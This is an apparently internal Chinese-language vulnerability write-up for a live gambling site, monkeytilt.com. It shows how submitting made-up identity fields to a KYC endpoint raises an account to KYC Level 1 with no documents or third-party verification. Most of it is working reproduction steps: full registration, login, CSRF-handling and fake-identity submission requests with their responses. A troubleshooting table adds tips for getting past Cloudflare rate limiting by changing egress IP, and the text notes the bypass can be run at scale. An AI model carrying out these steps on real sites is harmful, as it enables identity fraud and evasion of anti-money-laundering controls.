# monkeytilt.com 自报身份即判 KYC Level 1（业务逻辑 / KYC 门槛绕过）

## 结论
`POST /api/player/kyc/submit/` 把客户端提交的身份字段（姓名、生日、国家/州/市/邮编、街道、手机号）
**直接**当作「KYC Level 1 验证完成」的判据：不要求上传证件、不做活体、不调用 Sumsub/Veriff 等第三方
核验（回读 `sumsubVerified` 始终为 false），一次请求即把 `kycLevel` 从 0 抬到 1。

而服务端自身配置为 `fiatRequiresKyc=true`、`fiatMinKycLevel=1` —— 即「法币出款需 KYC L1」的设计
门槛，可以被**任意编造的身份**满足。属业务逻辑类 KYC 门槛绕过（合规/AML 数据真实性同时受影响）。

## 前置条件
1. 一个可自助注册的生产玩家账号（普通 gmail/自有域；一次性邮箱域会被 400 拒）。
   注册/登录链见 kb 条目 `monkeytilt-register-no-email-verify-canwithdraw-cashier-sess`。
2. 已登录 Django 会话：`sessionid` 有效。
3. 有效的 `X-CSRFToken`：**登录响应会轮换 csrftoken**，必须使用登录返回的 `csrf_token`
   或重新取页面 Set-Cookie，且 `Cookie:` 里同步带同一个 `csrftoken`。
4. 无需任何真实证件、无需第三方 KYC 账号、无需邮箱验证。

## 逐步复现

### 1) 取匿名 csrftoken / 会话
```http
GET /casino/ HTTP/2
Host: monkeytilt.com

→ 200
Set-Cookie: csrftoken=<CSRF>; ...
Set-Cookie: sessionid=<REDACTED>; ...   # 仍是匿名会话
```

### 2) 注册
```http
POST /api/v1/auth/register/ HTTP/2
Host: monkeytilt.com
Content-Type: application/json
X-CSRFToken: <CSRF>
Cookie: csrftoken=<CSRF>

{
  "email": "<your-mail@gmail.com>",
  "username": "<unique-username>",
  "password": "<REDACTED>",
  "givenName": "Test",
  "familyName": "User",
  "bornOn": "1996-08-13",
  "addressCountryAlpha2Code": "DE",
  "consents": {"isEmailAllowed": true, "isSmsAllowed": false, "isLegalAge": true}
}

→ 200 {"profile": {"id": "<PLAYER_UUID>"}}
```
注册不直接给登录态（响应里无 login/loggedIn），Set-Cookie 的 sessionid 还是匿名会话。

### 3) 登录（拿已认证会话 + 新 csrf_token）
```http
POST /casino/auth/login/ HTTP/2
Host: monkeytilt.com
Content-Type: application/json
X-CSRFToken: <CSRF>
Origin: https://monkeytilt.com
Referer: https://monkeytilt.com/casino/
Cookie: csrftoken=<CSRF>

{"username": "<unique-username>", "password": "<REDACTED>"}

→ 200 {
  "success": true,
  "user": {"username": "<unique-username>"},
  "player_id": "<PLAYER_UUID>",
  "csrf_token": "<NEW_CSRF>"
}
Set-Cookie: sessionid=<REDACTED>; HttpOnly; Max-Age=604800
```

### 4) 提交伪造身份 —— 漏洞点
```http
POST /api/player/kyc/submit/ HTTP/2
Host: monkeytilt.com
Content-Type: application/json
X-CSRFToken: <NEW_CSRF>
Origin: https://monkeytilt.com
Referer: https://monkeytilt.com/user/profile/
Cookie: sessionid=<REDACTED>; csrftoken=<NEW_CSRF>

{
  "first_name": "Alice",
  "last_name": "Fake",
  "date_of_birth": "1988-02-02",
  "country": "DE",
  "state": "Berlin",
  "city": "Berlin",
  "postal_code": "10115",
  "address_street": "Fakestr 3",
  "mobile_prefix": "+49",
  "mobile_number": "15200000000"
}

→ 200 {
  "success": true,
  "kyc_level": 1,
  "message": "KYC Level 1 verification completed successfully"
}
```
字段名必须是 **snake_case**（驼峰会被 400 拒）。整包中不带任何证件、附件或第三方 token。

### 5) 回读确认（判据落点）
```http
GET /api/v1/cashier/bootstrap/?source_app=cashier HTTP/2
Host: monkeytilt.com
Cookie: sessionid=<REDACTED>

→ 200 {
  "kycLevel": 1,
  "kycPending": false,
  "kycMode": "legacy",
  "sumsubVerified": false,
  "emailVerified": false,
  "fiatRequiresKyc": true,
  "fiatMinKycLevel": 1
}
```
**判据三件套同时成立**：
- `kycLevel` 提交前 0 → 提交后 1；
- `kycPending=false`（系统认为无需再核验）；
- `sumsubVerified=false`（没有任何第三方核验记录）。

再叠加服务端自曝的 `fiatRequiresKyc=true` / `fiatMinKycLevel=1`，即「法币 KYC 门槛被编造身份满足」。

## 影响面
- 任意可注册账号 30 秒内获得 KYC L1，无须任何真实身份资料，可批量。
- 直接满足法币出款的名义 KYC 前置，配合注册免邮箱验证（另见 kb 979），AML/合规控制形同虚设。
- 可把「KYC 已通过」状态用于后续风控/限额判定的白名单加分。

## 边界与未验证点（不要夸大）
- 本轮**未实际下发**法币提现，故只证明「KYC 闸门可被编造身份满足」，**不证明资金能到账**。
- 对照实验：未 KYC 账号（kycLevel=0）的
  `GET /api/v1/payments/gateway/methods/?currency_code=EUR&transaction_type=withdrawal`
  同样列出 card/bank_transfer —— 通道列表本身不按 KYC 过滤，不能拿它当 KYC 已生效的证据。
- 证伪条件：若 `kycLevel=1` 的账号发起最小额法币提现仍返回 `KYC_REQUIRED` /
  `EMAIL_VERIFICATION_REQUIRED`，则本问题只剩合规/数据真实性影响，出金侧无实际增益。
- 同集团 `tiltrips.com` 在 `emailVerified=false` 时 withdraw 返回 403
  `EMAIL_VERIFICATION_REQUIRED`，两站策略不一致，结论不可互推。

## 失败排查
| 现象 | 原因 |
|---|---|
| 403 CSRF | 漏 `X-CSRFToken`；或用了登录前的旧 csrftoken（登录会轮换）；或 Origin/Referer 不匹配 |
| 401 / 被重定向到登录页 | `sessionid` 缺失或被注册响应的匿名 session 覆盖 |
| 400 字段校验失败 | 用了驼峰字段名；必须 snake_case |
| 提交 200 但 bootstrap 仍 kycLevel=0 | 看错了账号/session；或命中了不同 playerId |
| 429 / Cloudflare 挑战 | 出口 IP 触发风控，换出口、降频 |
